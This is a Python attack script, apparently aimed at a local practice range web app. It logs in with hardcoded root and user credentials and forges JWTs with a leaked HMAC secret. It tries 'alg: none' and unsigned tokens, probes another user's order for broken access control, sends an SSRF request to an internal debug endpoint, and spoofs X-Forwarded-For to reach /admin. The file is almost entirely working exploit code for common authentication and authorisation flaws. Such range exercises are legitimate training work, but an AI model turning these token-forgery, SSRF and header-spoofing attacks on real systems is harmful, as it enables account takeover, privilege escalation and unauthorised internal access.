import json, base64, hmac, hashlib, time, urllib.request, urllib.error

BASE = "http://127.0.0.1:8890"
SECRET = b"range-demo-secret-do-not-reuse"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
def jwt(payload, alg="HS256", sign=True, key=SECRET):
    h = b64u(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    if alg.lower() == "none":
        return f"{h}.{p}."
    if not sign:
        return f"{h}.{p}.invalidsig"
    sig = b64u(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

def req(method, path, headers=None, body=None):
    data = None; h = dict(headers or {})
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=6) as resp:
            return resp.status, resp.read(400).decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(250).decode("utf-8","replace")
    except Exception as e:
        return None, "ERR:"+str(e)

# get real login token
st, b = req("POST", "/api/login", body={"username":"alice","password":"alice123"})
tok_login = json.loads(b).get("token") if st==200 else None
st2, b2 = req("POST", "/api/login", body={"username":"root","password":"S3cr3t-R00t!2026"})
tok_root = json.loads(b2).get("token") if st2==200 else None
print("login alice", st, "root", st2)

exp = int(time.time()) + 3600
t_forged_alice = jwt({"sub":"alice","role":"user","tenant":"t1","exp":exp})
t_forged_root  = jwt({"sub":"root","role":"admin","tenant":"t0","exp":exp})
t_none_alice   = jwt({"sub":"alice","role":"user","tenant":"t1","exp":exp}, alg="none")
t_badsig       = jwt({"sub":"alice","role":"user","tenant":"t1","exp":exp}, sign=False)

def H(t): return {"Authorization":"Bearer "+t} if t else {}

print("\n== /api/orders/3 (owner root) ==")
for name,t in [("anon",None),("alice_login_noexp",tok_login),("forged_alice_exp",t_forged_alice),
               ("forged_root_exp",t_forged_root),("alg_none",t_none_alice),("bad_sig",t_badsig)]:
    print(f"  {name:20s}", req("GET","/api/orders/3",H(t))[0])
print("\n== /api/user/profile ==")
for name,t in [("anon",None),("forged_alice_exp",t_forged_alice),("forged_root_exp",t_forged_root)]:
    print(f"  {name:20s}", req("GET","/api/user/profile",H(t)))
print("\n== /api/coupon/redeem (code WELCOME50) ==")
for name,t in [("anon",None),("forged_alice_exp",t_forged_alice)]:
    print(f"  {name:20s}", req("POST","/api/coupon/redeem",H(t),{"code":"WELCOME50"}))
print("\n== /api/fetch SSRF ==")
for name,t in [("anon",None),("forged_alice_exp",t_forged_alice)]:
    print(f"  {name:20s}", req("GET","/api/fetch?url=http://127.0.0.1:8890/api/internal/debug",H(t)))
print("\n== /admin XFF ==")
for name,h in [("anon",{}),("XFF only",{"X-Forwarded-For":"127.0.0.1"}),
               ("XFF+Host",{"X-Forwarded-For":"127.0.0.1","X-Forwarded-Host":"x"})]:
    print(f"  {name:20s}", req("GET","/admin",h))
print("\n== /api/internal/debug ==")
for name,h in [("anon",{}),("X-Internal-Token",{"X-Internal-Token":"internal-service-token-7f2a"})]:
    print(f"  {name:20s}", req("GET","/api/internal/debug",h)[0])
